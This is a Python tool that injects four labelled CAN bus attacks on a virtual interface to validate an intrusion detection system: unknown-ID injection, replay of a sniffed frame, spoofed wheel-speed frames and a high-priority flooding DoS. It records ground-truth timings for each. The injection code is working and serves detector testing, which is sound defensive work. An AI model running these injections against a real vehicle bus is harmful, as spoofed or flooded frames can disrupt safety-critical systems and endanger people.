#!/usr/bin/env python3
"""
Module 3: Labelled CAN Attack Generator for IDS Validation
Simulates 4 attack scenarios and records ground-truth timestamps.
"""

import csv
import os
import time
from datetime import datetime, timezone
import can


class AttackSimulator:
    def __init__(self, channel: str = "vcan0"):
        self.bus = can.Bus(interface="socketcan", channel=channel)
        os.makedirs("logs", exist_ok=True)
        self.gt_path = "logs/ground_truth.csv"
        if not os.path.exists(self.gt_path):
            with open(self.gt_path, "w", newline="", encoding="utf-8") as f:
                csv.writer(f).writerow(["start_utc", "end_utc", "scenario", "target_id", "frames_sent"])

    def _record_gt(self, start_ts: str, end_ts: str, scenario: str, target_id: str, count: int) -> None:
        with open(self.gt_path, "a", newline="", encoding="utf-8") as f:
            csv.writer(f).writerow([start_ts, end_ts, scenario, target_id, count])

    def unknown_id_attack(self, duration: float = 3.0) -> None:
        """Inject rogue diagnostic/fuzzing ID 0x666."""
        print("[!] Running Attack 1: Unknown CAN ID (0x666)...")
        start_ts = datetime.now(timezone.utc).isoformat()
        end_time = time.time() + duration
        count = 0
        while time.time() < end_time:
            msg = can.Message(arbitration_id=0x666, data=[0xDE, 0xAD, 0xBE, 0xEF, 0x01, 0x02, 0x03, 0x04], is_extended_id=False)
            self.bus.send(msg)
            count += 1
            time.sleep(0.1)
        self._record_gt(start_ts, datetime.now(timezone.utc).isoformat(), "UNKNOWN_CAN_ID", "0x666", count)
        print(f"[+] Sent {count} unauthorized frames.")

    def replay_attack(self, duration: float = 3.0) -> None:
        """Capture one legitimate 0x100 frame and rapidly replay identical payload."""
        print("[!] Sniffing one 0x100 frame to replay...")
        captured = None
        while captured is None:
            msg = self.bus.recv(timeout=1.0)
            if msg and msg.arbitration_id == 0x100:
                captured = msg

        print(f"[!] Running Attack 2: Replay-Like Injection on 0x100 ({captured.data.hex().upper()})...")
        start_ts = datetime.now(timezone.utc).isoformat()
        end_time = time.time() + duration
        count = 0
        while time.time() < end_time:
            replay_msg = can.Message(arbitration_id=0x100, data=captured.data, is_extended_id=False)
            self.bus.send(replay_msg)
            count += 1
            time.sleep(0.015)  # 15 ms (well below 50 ms replay threshold)
        self._record_gt(start_ts, datetime.now(timezone.utc).isoformat(), "REPLAY_LIKE_TRAFFIC", "0x100", count)
        print(f"[+] Replayed {count} identical frames.")

    def frequency_spoof_attack(self, duration: float = 3.0) -> None:
        """Inject changing spoofed wheel speeds on 0x200 at 50 Hz (normal is 20 Hz)."""
        print("[!] Running Attack 3: Frequency Anomaly / Spoofing on 0x200...")
        start_ts = datetime.now(timezone.utc).isoformat()
        end_time = time.time() + duration
        count = 0
        while time.time() < end_time:
            fake_speed = 0xFF if count % 2 == 0 else 0xFE
            msg = can.Message(arbitration_id=0x200, data=[0x00, fake_speed, 0x00, fake_speed, 0x00, fake_speed, 0x00, fake_speed], is_extended_id=False)
            self.bus.send(msg)
            count += 1
            time.sleep(0.02)  # +50 Hz on top of 20 Hz baseline = ~70 Hz
        self._record_gt(start_ts, datetime.now(timezone.utc).isoformat(), "FREQUENCY_ANOMALY", "0x200", count)
        print(f"[+] Injected {count} high-frequency spoofed frames.")

    def flooding_dos_attack(self, duration: float = 3.0) -> None:
        """Saturate bus with high-priority 0x000 frames (~250 fps)."""
        print("[!] Running Attack 4: CAN Bus Flooding DoS (0x000)...")
        start_ts = datetime.now(timezone.utc).isoformat()
        end_time = time.time() + duration
        count = 0
        while time.time() < end_time:
            msg = can.Message(arbitration_id=0x000, data=[0x00] * 8, is_extended_id=False)
            self.bus.send(msg)
            count += 1
            time.sleep(0.004)  # ~250 fps
        self._record_gt(start_ts, datetime.now(timezone.utc).isoformat(), "CAN_BUS_FLOODING", "0x000", count)
        print(f"[+] Flooded {count} dominant 0x000 frames.")

    def shutdown(self) -> None:
        self.bus.shutdown()


if __name__ == "__main__":
    sim = AttackSimulator()
    menu = """
Select Attack Scenario to Inject on vcan0:
  1) Unknown CAN ID (0x666)
  2) Replay-Like Traffic (0x100 duplicate payload burst)
  3) Frequency Anomaly (0x200 spoofed speed spike)
  4) CAN Bus Flooding DoS (0x000 saturation)
  5) Run All 4 Scenarios Sequentially (Full Evaluation)
  0) Exit
"""
    try:
        while True:
            print(menu)
            choice = input("Enter choice [0-5]: ").strip()
            if choice == "1":
                sim.unknown_id_attack()
            elif choice == "2":
                sim.replay_attack()
            elif choice == "3":
                sim.frequency_spoof_attack()
            elif choice == "4":
                sim.flooding_dos_attack()
            elif choice == "5":
                sim.unknown_id_attack()
                time.sleep(3)
                sim.replay_attack()
                time.sleep(3)
                sim.frequency_spoof_attack()
                time.sleep(3)
                sim.flooding_dos_attack()
                print("\n[+] Full 4-scenario evaluation sequence complete!")
            elif choice == "0":
                break
    finally:
        sim.shutdown()
